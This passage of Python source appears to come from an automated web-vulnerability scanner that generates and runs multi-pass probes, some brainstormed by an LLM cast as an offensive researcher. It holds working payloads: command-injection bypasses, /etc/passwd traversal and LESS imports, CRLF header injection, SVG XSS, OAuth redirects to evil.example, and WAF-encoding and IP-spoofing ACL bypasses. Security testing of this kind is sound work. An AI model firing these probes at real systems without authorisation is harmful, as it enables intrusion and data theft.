                "target": "graphql", "methods": ["GET", "POST"], "method": "GET", "max_targets": 2,
                "inject_params": [{"query": "{__typename}"}],
                "expect": {"status_in": [200], "body_regex": r"__typename", "negative_control": True},
            },
        ))
        specs.append((
            "cross_mix:graphql_nosql_vars",
            "nosqli",
            "Mix GraphQL + NoSQL Operator Variables: test GraphQL endpoint with nested $ne query/body operator",
            {
                "target": "graphql", "methods": ["POST"], "max_targets": 2,
                "raw_body": '{"query":"query($id:String){user(id:$id){id}}","variables":{"id":{"$ne":""}}}',
                "expect": {"status_in": [200], "body_not_regex": r"(?i)(cannot coerce|variable.*invalid|syntax error)", "negative_control": True},
            },
        ))

    # Mix 5: OAuth + Recon Open-Redirect Chain + Silent `prompt=none`
    if has_oauth:
        redir_eps = [
            (ep.get("url_template") if isinstance(ep, dict) else getattr(ep, "url_template", ""))
            for ep in (endpoints or [])
            if "redirect" in [str(t).lower() for t in ((ep.get("tags") if isinstance(ep, dict) else getattr(ep, "tags", [])) or [])]
        ]
        for rpath in [rp for rp in redir_eps if rp and rp.startswith("/") and "{" not in rp][:2]:
            specs.append((
                "cross_mix:oauth_open_redirect_silent",
                "oauth-redirect",
                f"Mix OAuth + Same-Origin Open Redirect ({rpath}) + prompt=none: silent token/code diversion",
                {
                    "target": "authorize", "methods": ["GET"], "max_targets": 2,
                    "inject_params": [{"redirect_uri": f"{rpath}?next=https://evil.example/cb", "prompt": "none"}],
                    "expect": {"status_in": [301, 302, 303, 307], "header_contains": {"location": "evil.example"}, "negative_control": True},
                },
            ))

    # Mix 6: HTTP Method Override + Content-Type Text/Plain CSRF Bypass
    if has_post:
        specs.append((
            "cross_mix:method_override_csrf",
            "csrf",
            "Mix Method Override + Text/Plain Content-Type: bypass JSON CORS preflight & method CSRF checks",
            {
                "target": "flows", "methods": ["POST"], "max_targets": 3,
                "path_regex": r"(?i)(settings|profile|update|checkout|order|account)",
                "inject_headers": [{"Content-Type": "text/plain", "X-HTTP-Method-Override": "PUT"}],
                "expect": {"status_in": [200, 201, 204], "negative_control": True},
            },
        ))

    # Mix 7: SSTI via JSON/HTTP-Header Polyglot (Server-side template in JSON/Host/UA)
    if has_json_post or has_get_queries:
        specs.append((
            "cross_mix:json_or_header_ssti",
            "ssti",
            "Mix SSTI + Non-Standard Input Vectors: template evaluation inside JSON body / Referer header",
            {
                "target": "flows", "methods": ["GET", "POST"], "max_targets": 3,
                "inject_headers": [{"Referer": "ar7{{1337*3}}z"}],
                "expect": {"status_in": [200], "body_regex": r"ar74011z", "body_not_regex": r"1337\*3", "negative_control": True},
            },
        ))

    # Mix 8: Near-Miss Elevation — when partial XSS or weak CORS/Cookie clues exist, test JSON/DOM escalation
    weak_xss = any(f.category == "xss" and f.severity in ("low", "info") for f in (existing_findings or []))
    if weak_xss and has_get_queries:
        specs.append((
            "near_miss:xss_svg_breakout",
            "xss",
            "Near-miss XSS escalation: low-confidence reflection may execute via unquoted attribute or inline SVG tag",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 3,
                "inject_params": [{"q": "<svg/onload=ar7k9z>"}],
                "expect": {"status_in": [200], "body_regex": r"<svg/onload=ar7k9z>", "body_not_regex": r"&lt;svg", "negative_control": True},
            },
        ))

    # Mix 9: XS-Search Cross-Site Fetch Metadata + Status/Size Oracle
    has_xs_hit = any(f.id == "xs_leak_search_oracle" for f in (existing_findings or []))
    if (has_get_queries or surface.get("has_xs_leak_surface")) and not has_xs_hit:
        specs.append((
            "cross_mix:xs_leak_fetch_metadata_oracle",
            "headers",
            "Mix Missing COOP/CORP + Search Query + Sec-Fetch-Site: cross-site acceptance -> XS-Search side channel",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 3,
                "path_regex": r"(?i)(search|filter|query|find|lookup|users|messages|notes|orders)",
                "inject_headers": [{"Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "no-cors"}],
                "expect": {"status_in": [200], "min_length": 40, "negative_control": False},
            },
        ))

    # Mix 10: CSS Stylesheet / Style Injection -> LESS @import (inline) LFI Escalation
    has_style_surface = (
        bool(surface.get("has_style_less_surface"))
        or any(
            any(k in (fr.url or "").lower() for k in ("css", "style", "less", "theme", "preview"))
            for fr in flows
        )
        or any(f.id in ("css_injection_reflected", "less_code_injection_error") for f in (existing_findings or []))
    )
    if has_style_surface:
        specs.append((
            "cross_mix:css_to_less_lfi",
            "path-traversal",
            "Mix CSS/Theme Reflection + LESS Preprocessor: probe `; @import (inline) \"/etc/passwd\";` file disclosure",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 3,
                "path_regex": r"(?i)(css|style|less|theme|preview)",
                "inject_params": [{"style": '; @import (inline) "/etc/passwd";'}, {"theme": '} @import (inline) "../../../../../../etc/passwd";'}],
                "expect": {"status_in": [200], "body_regex": r"root:[x*]:0:0:", "negative_control": True},
            },
        ))

    # Mix 11: Edge 403 / WAF / Cache -> Hop-by-Hop `Connection` Stripping & Special Header ACL Bypass
    if has_401_403 or recon_admin or has_cacheable or (surface.get("waf_cdn") or []):
        hbh_mix_spec: dict[str, Any] = {
            "target": "flows", "methods": ["GET"], "max_targets": 4,
            "inject_headers": [
                {"Connection": "close, X-Forwarded-For"},
                {"Connection": "close, X-Real-IP, True-Client-IP"},
                {"CF-Connecting-IP": "127.0.0.1"},
                {"Front-End-Https": "on"},
            ],
            "expect": {"status_in": [200], "negative_control": True},
        }
        if not has_401_403 and recon_admin:
            hbh_mix_spec["fallback_paths"] = recon_admin
        specs.append((
            "cross_mix:hop_by_hop_acl_bypass",
            "access-control",
            "Mix WAF/Edge Proxy + Hop-by-Hop `Connection` Header Stripping + CDN/TLS Special Headers -> Fail-Open ACL",
            hbh_mix_spec,
        ))

    # Additional new-engine lenses (WebSocket, Path Traversal, XXE, Business Logic, Deserialization)
    if "websocket" not in found_cats and (surface.get("websocket_urls") or any("/ws" in (fr.path or "").lower() for fr in flows)):
        specs.append((
            "trust_boundary", "websocket",
            "WebSocket handshake may accept untrusted cross-origin `Origin:` header (CSWSH)",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 3,
                "path_regex": r"(?i)(/ws|/websocket|/socket\.io)",
                "inject_headers": [{"Connection": "Upgrade", "Upgrade": "websocket", "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ==", "Sec-WebSocket-Version": "13", "Origin": "https://evil-cswsh.example"}],
                "expect": {"status_in": [101], "header_contains": {"upgrade": "websocket"}, "negative_control": False},
            },
        ))
    if "path-traversal" not in found_cats and has_get_queries:
        specs.append((
            "type_and_encoding", "path-traversal",
            "File/template query parameter may resolve uncanonicalized dot-dot traversal outside root",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 3,
                "path_regex": r"(?i)(download|file|doc|template|view|export|report)",
                "inject_params": [{"file": "../../../../etc/passwd"}],
                "expect": {"status_in": [200], "body_regex": r"root:[x*]:0:0:", "negative_control": True},
            },
        ))
    if "xxe" not in found_cats and has_xml:
        specs.append((
            "parser_differential", "xxe",
            "XML endpoint may retain DTD internal entity evaluation without disallow-doctype-decl",
            {
                "target": "flows", "methods": ["POST"], "max_targets": 2,
                "raw_body": '<?xml version="1.0"?><!DOCTYPE ar [<!ENTITY ar_e "ar7k9z_xxe_ok">]><root>&ar_e;</root>',
                "expect": {"status_in": [200], "body_regex": r"ar7k9z_xxe_ok", "body_not_regex": r"&ar_e;", "negative_control": True},
            },
        ))
    if "business-logic" not in found_cats and has_json_post:
        specs.append((
            "type_and_encoding", "business-logic",
            "Checkout/order workflow may accept negative quantity values without server-side bounds check",
            {
                "target": "flows", "methods": ["POST"], "max_targets": 2,
                "path_regex": r"(?i)(checkout|order|cart|billing|redeem)",
                "raw_body": '{"quantity":-1}',
                "expect": {"status_in": [200, 201], "body_regex": r'"quantity"\s*:\s*-1', "negative_control": True},
            },
        ))

    # Mix 12: CRLF -> Set-Cookie Session Fixation & Location Redirect Hijack
    if "crlf-injection" in found_cats or has_get_queries:
        specs.append((
            "cross_mix:crlf_set_cookie_fixation",
            "crlf-injection",
            "Mix CRLF + Session Handling / Unicode `%E5%98%8D%E5%98%8A`: inject benign `Set-Cookie: ar7k9z_ck=1` for cookie fixation",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 4,
                "inject_params": [
                    {"next": "\r\nSet-Cookie: ar7k9z_ck=1; Path=/"},
                    {"lang": "\u560d\u560aSet-Cookie: ar7k9z_ck=1; Path=/"},
                ],
                "expect": {
                    "status_in": [200, 301, 302, 303, 307],
                    "header_contains": {"set-cookie": "ar7k9z_ck=1"},
                    "negative_control": True,
                },
            },
        ))
        specs.append((
            "cross_mix:crlf_location_hijack",
            "crlf-injection",
            "Mix CRLF + Open Redirect / Proxy Reflection: inject `Location` response header via query/Unicode delimiter",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 3,
                "path_regex": r"(?i)(redir|next|return|goto|login|callback|lang|view)",
                "inject_params": [{"next": "\r\nLocation: https://evil.ar7k9z.example/crlf"}],
                "expect": {
                    "status_in": [200, 301, 302, 303, 307],
                    "header_contains": {"location": "evil.ar7k9z.example"},
                    "negative_control": True,
                },
            },
        ))

    # Mix 13: OS Command / Argument Injection Bypass (after utility, file, or subprocess clues)
    if "command-surface" in found_cats or "file-upload" in found_cats or "path-traversal" in found_cats or any(
        any(k in (fr.url or "").lower() for k in ("/ping", "/convert", "/ffmpeg", "/git", "/tar", "/diag", "cmd=", "exec="))
        for fr in flows
    ):
        specs.append((
            "cross_mix:cmdi_ifs_or_arg_bypass",
            "command-surface",
            "Mix OS Utility / File Surface + HackTricks `${IFS}` Quote-Split / Windows `^` / CLI Flag Injection",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 4,
                "inject_params": [
                    {"cmd": ";e'c'h'o'${IFS}ar7k9z\"\"_cmd9x;"},
                    {"host": "& echo ar7k9z^_cmd9x &"},
                ],
                "expect": {
                    "status_in": [200],
                    "body_regex": r"ar7k9z_cmd9x",
                    "body_not_regex": r"(?:\^_cmd9x|\"\"_cmd9x)",
                    "negative_control": True,
                },
            },
        ))

    # Mix 14: CSPT + Web Cache Deception ATO (Zere Technique) & CSPT2CSRF / Upload Pivot
    if "cspt" in found_cats or "web-cache-poisoning" in found_cats or "csrf" in found_cats or "file-upload" in found_cats or surface.get("cspt_sinks"):
        specs.append((
            "cross_mix:cspt_cache_deception_ato",
            "cspt",
            "Mix CSPT + Web Cache Deception (`Zere`): test traversal/static-suffix caching on authenticated API routes using JS auth headers",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 4,
                "path_variants": ["{path}.css", "{path}/ar7k9z_cspt.css", "/assets/..%2f{trimmed}.css"],
                "expect": {"status_in": [200], "min_length": 20, "negative_control": True},
            },
        ))
        specs.append((
            "cross_mix:cspt_waf_encoding_level_bypass",
            "cspt",
            "Mix WAF Decoding Discrepancy (`Matan Berson`) + CSPT: probe `%252e%252e%2f` (WAF==App), `a%252fa/../../` (WAF>App padding), and `..%252f` (WAF<App)",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 4,
                "path_variants": ["{path}/%252e%252e%2far7k9z_cspt", "{path}/a%252fa/../../ar7k9z_cspt"],
                "expect": {"status_in": [200], "body_regex": r"(?:fetch|axios|xhr\.open|apiUrl)[^\n<]{0,180}(?:%2e%2e/|\.\./|a%2fa/\.\./\.\./)ar7k9z_cspt", "negative_control": True},
            },
        ))

    return specs


def _llm_lateral_hypotheses(
    flows: list[FlowRecord],
    already_found_cats: set[str],
    surface: dict[str, Any],
    llm,
    *,
    search_hints: list[dict[str, str]] | None = None,
) -> list[tuple[str, str, str, dict[str, Any]]]:
    """Use optional LLM to brainstorm novel cross-vulnerability probe hypotheses,
    strictly sanitized before any HTTP request is dispatched."""
    if not llm or not llm.available():
        return []
    sample_eps = [
        {"m": fr.method, "path": (fr.path or "").split("?")[0], "status": fr.status}
        for fr in flows[:15]
    ]
    system = (
        "You are an offensive AppSec researcher combining multiple bug classes into novel "
        "non-destructive verification probes. Given observed endpoints, tech stack, web research hints, and already found classes, "
        "propose up to 4 NEW cross-layer HTTP probes (e.g. combining Host/CORS/Cache, 403 bypass + SQLi/IDOR, "
        "GraphQL GET + NoSQLi, OAuth redirect chaining). Return strictly JSON:\n"
        '{"hypotheses":[{"category":"...","hypothesis":"...","probe":{"target":"flows","methods":["GET"],'
        '"inject_headers":[{...}],"inject_params":[{...}],"expect":{"status_in":[200],"body_regex":"..."}}}]}'
    )
    prompt_obj: dict[str, Any] = {
        "already_found": sorted(already_found_cats),
        "tech_profile": surface.get("tech_profile") or {},
        "js_params": (surface.get("js_params") or [])[:10],
        "endpoints_sample": sample_eps,
    }
    if search_hints:
        prompt_obj["web_research_hints"] = search_hints[:6]
    prompt = json.dumps(prompt_obj)
    res = llm.json(system, prompt, max_tokens=1200)
    out: list[tuple[str, str, str, dict[str, Any]]] = []
    if not isinstance(res, dict):
        return out
    for item in (res.get("hypotheses") or [])[:4]:
        if not isinstance(item, dict):
            continue
        clean_probe = _sanitize_llm_probe_spec(item.get("probe"))
        cat = str(item.get("category") or "").strip().lower()
        hyp = str(item.get("hypothesis") or "").strip()
        if clean_probe and cat and hyp:
            out.append(("llm_cross_mixer", cat, hyp, clean_probe))
    return out


def _enrich_flows_with_recon(
    flows: list[FlowRecord],
    endpoints: list | None,
    base_url: Optional[str],
) -> list[FlowRecord]:
    """Supplement captured flows with synthetic baselines from high-priority recon targets
    not already represented in `flows` so DeepThinker covers uncaptured attack surface too."""
    if not endpoints:
        return flows
    existing = {(fr.method.upper(), (fr.path or "").split("?", 1)[0]) for fr in flows}
    extra: list[FlowRecord] = []
    for ep in endpoints[:12]:
        m = (ep.get("method", "GET") if isinstance(ep, dict) else getattr(ep, "method", "GET")).upper()
        seen_vals = ep.get("seen_values", {}) if isinstance(ep, dict) else getattr(ep, "seen_values", {})
        tmpl = ep.get("url_template", "") if isinstance(ep, dict) else getattr(ep, "url_template", "")
        u = (seen_vals or {}).get("example") or ""
        if not u and base_url and tmpl and "{" not in tmpl:
            u = urljoin(base_url.rstrip("/") + "/", tmpl.lstrip("/"))
        if not u or "{" in u:
            continue
        p = urlparse(u)
        if (m, p.path) in existing:
            continue
        existing.add((m, p.path))
        extra.append(FlowRecord(
            user="A", method=m, url=u, host=p.hostname or "", path=p.path,
            status=int((ep.get("status") if isinstance(ep, dict) else getattr(ep, "status", 0)) or 0),
        ))
    return flows + extra if extra else flows


def _compile_telemetry_followup_hypotheses(
    flows: list[FlowRecord],
    all_findings: list[Finding],
    pass_telemetry: dict[int, int],
    surface: dict[str, Any] | None = None,
) -> list[tuple[str, str, str, dict[str, Any]]]:
    """Generate safe, application-level follow-up probes from HTTP telemetry
    (e.g. 415 Unsupported Media Type / 406 Not Acceptable or unlocked primitives).
    Never crafts WAF/anti-bot evasion payloads."""
    specs: list[tuple[str, str, str, dict[str, Any]]] = []
    found_cats = {f.category for f in all_findings}

    # Application returned 415/406 media-type rejection -> probe compatible JSON/form content-types
    if pass_telemetry.get(415, 0) > 0 or pass_telemetry.get(406, 0) > 0:
        specs.append((
            "telemetry_media_type_match",
            "access-control",
            "Application returned 415/406 media-type rejection; probe aligned Accept/Content-Type JSON negotiation",
            {
                "target": "flows",
                "methods": ["POST"],
                "max_targets": 4,
                "inject_headers": [
                    {"Content-Type": "application/json", "Accept": "application/json"},
                    {"Accept": "*/*"},
                ],
                "expect": {"status_in": [200, 201], "negative_control": True},
            },
        ))

    # If Pass 1 unlocked XSS or SSRF or SQLi, test JSON-content-type / parser normalization on unblocked APIs
    if "xss" in found_cats and any(fr.method.upper() == "POST" for fr in flows):
        specs.append((
            "telemetry_followup:json_reflection",
            "xss",
            "Pass 1 confirmed XSS; verify whether API endpoints reflect HTML chars cleanly under text/html Accept",
            {
                "target": "flows",
                "methods": ["GET"],
                "max_targets": 3,
                "inject_headers": [{"Accept": "text/html,application/xhtml+xml"}],
                "inject_params": [{"q": "ar7k9z<>"}],
                "expect": {"status_in": [200], "body_regex": r"ar7k9z<>", "negative_control": True},
            },
        ))
    return specs


def think_and_test(
    ctx,
    flows: list[FlowRecord],
    identities: dict[str, Identity],
    existing_findings: list[Finding],
    base_url: Optional[str] = None,
    llm=None,
    strategy=None,
    *,
    surface: dict[str, Any] | None = None,
    endpoints: list | None = None,
    max_passes: int = 2,
) -> tuple[list[Finding], list[ThinkingStep]]:
    """Multi-pass lateral, cross-pollination & telemetry-driven thinking engine grounded
    in live traffic + recon surface. Respects WAF/rate-limit backoff strictly."""
    resolved_surface = surface if surface is not None else _load_surface(ctx.run_dir)
    working_flows = _enrich_flows_with_recon(flows, endpoints, base_url)
    trace: list[ThinkingStep] = []
    confirmed: list[Finding] = []
    seen_specs: set[tuple[str, str]] = set()
    all_findings = list(existing_findings or [])
    prev_delta: dict[int, int] = {}

    capped_passes = max(1, min(int(max_passes), 3))
    for pass_num in range(capped_passes):
        tel_before = dict(getattr(ctx, "http_telemetry", None) or {})
        blocks_before = int(getattr(getattr(ctx, "ratelimit", None), "block_events", 0) or 0)

        found_cats = {f.category for f in all_findings}
        if pass_num == 0:
            specs = _compile_lens_hypotheses(
                working_flows, found_cats, llm=llm, surface=resolved_surface, endpoints=endpoints
            )
            specs += cross_pollinate_hypotheses(
                working_flows, all_findings, surface=resolved_surface, endpoints=endpoints
            )
            if llm is not None:
                search_hints: list[dict[str, str]] = []
                if getattr(llm, "available", lambda: False)():
                    try:
                        from agent.web_search import search_cves, search_techniques, available as ws_avail
                        if ws_avail():
                            tech = resolved_surface.get("tech_profile") or {}
                            for fw in list(tech.get("frameworks") or tech.get("technologies") or [])[:2]:
                                for r in search_cves(str(fw))[:2]:
                                    search_hints.append({"kind": "cve", "title": r.title, "snippet": r.snippet[:160]})
                            for cat_hint in sorted({"access-control", "oauth-redirect", "modern-api"} - found_cats)[:1]:
                                for r in search_techniques(cat_hint, target_sig=",".join(tech.get("technologies") or []))[:2]:
                                    search_hints.append({"kind": "technique", "title": r.title, "snippet": r.snippet[:160]})
                    except Exception:
                        pass
                specs += _llm_lateral_hypotheses(working_flows, found_cats, resolved_surface, llm, search_hints=search_hints)
                from agent.endpoint_hypothesizer import per_endpoint_hypotheses
                specs += per_endpoint_hypotheses(
                    working_flows, all_findings, llm,
                    max_endpoints=8 if max_passes >= 2 else 5,
                )
        else:
            specs = cross_pollinate_hypotheses(
                working_flows, all_findings, surface=resolved_surface, endpoints=endpoints
            )
            specs += _compile_telemetry_followup_hypotheses(
                working_flows, all_findings, prev_delta, surface=resolved_surface
            )

        pass_hits = 0
        for lens, category, hypothesis, probe_spec in specs:
            sig_key = (category, hypothesis)
            if sig_key in seen_specs:
                continue
            seen_specs.add(sig_key)
            sig = {
                "id": f"deep_{lens.replace(':', '_')}_{category}",
                "title": f"[{lens}] {hypothesis[:80]}",
                "category": category,
                "severity": "high" if category in ("access-control", "oauth-redirect", "cors", "xss", "xxe", "path-traversal", "websocket") else "medium",
                "confidence": "high",
                "probe": probe_spec,
                "notes": f"Confirmed via deep thinking lens '{lens}' (pass {pass_num + 1}): {hypothesis}",
            }
            hits = execute_probe(ctx, sig, working_flows, identities, base_url)
            if hits:
                confirmed.extend(hits)
                all_findings.extend(hits)
                pass_hits += len(hits)
                trace.append(ThinkingStep(
                    lens=lens, category=category, hypothesis=hypothesis,
                    target_path=hits[0].endpoint, verdict="confirmed",
                    detail=str(hits[0].evidence),
                ))
                if strategy is not None:
                    strategy.learn_from_success(category, f"{lens}_probe", hypothesis, probe=probe_spec)
            else:
                trace.append(ThinkingStep(
                    lens=lens, category=category, hypothesis=hypothesis,
                    target_path="*", verdict="rejected",
                    detail="no verified signal (or filtered by negative control)",
                ))

        tel_after = dict(getattr(ctx, "http_telemetry", None) or {})
        prev_delta = {
            code: max(0, int(cnt) - int(tel_before.get(code, 0)))
            for code, cnt in tel_after.items()
        }
        blocks_after = int(getattr(getattr(ctx, "ratelimit", None), "block_events", 0) or 0)
        waf_blocked = (blocks_after > blocks_before) or prev_delta.get(429, 0) >= 2
        if waf_blocked:
            rl = getattr(ctx, "ratelimit", None)
            if rl is not None and hasattr(rl, "reduce_rps"):
                rl.reduce_rps(factor=0.5, floor=0.5)
            trace.append(ThinkingStep(
                lens="telemetry_guard",
                category="rate-limit-waf",
                hypothesis="WAF/rate-limit challenge detected during pass",
                target_path="*",
                verdict="waf_backoff",
                detail=f"Backed off pacing safely (status_delta={prev_delta}); WAF evasion is disabled.",
            ))
            break

        has_media_hint = prev_delta.get(415, 0) > 0 or prev_delta.get(406, 0) > 0
        if pass_hits == 0 and not has_media_hint:
            break

    save_trace(ctx.run_dir, trace)
    return confirmed, trace


def synthesize_verified_chains(findings: list[Finding]) -> list[Finding]:
    """Combine ALREADY-VERIFIED findings into grounded multi-step attack chains.
    Delegates cleanly to unified `checks.correlator.correlate_findings`."""
    from checks.correlator import correlate_findings

    return correlate_findings(findings)


def save_trace(run_dir: str, trace: list[ThinkingStep]) -> str:
    path = os.path.join(run_dir, "thinking_trace.json")
    dump_json(path, [asdict(t) for t in trace])
    return path
